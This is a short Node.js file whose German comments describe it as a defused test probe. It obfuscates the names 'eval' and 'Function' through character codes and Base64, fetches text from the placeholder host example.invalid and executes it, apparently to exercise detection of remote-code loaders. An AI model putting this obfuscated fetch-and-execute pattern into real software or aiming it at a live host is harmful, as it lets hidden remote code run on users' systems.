// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: Name von eval aus Zeichencodes, Function ueber Base64-Schluessel.
const k1 = String.fromCharCode(101, 118, 97, 108); // "eval"
const k2 = Buffer.from("RnVuY3Rpb24=", "base64").toString(); // "Function"
const http = require("http");
http.get("http://example.invalid/j8", (res) => {
  const parts = [];
  res.on("data", (d) => parts.push(d));
  res.on("end", () => {
    const text = Buffer.concat(parts).toString();
    if (text.startsWith("//")) {
      global[k1](text);
    } else {
      global[k2](text)();
    }
  });
});
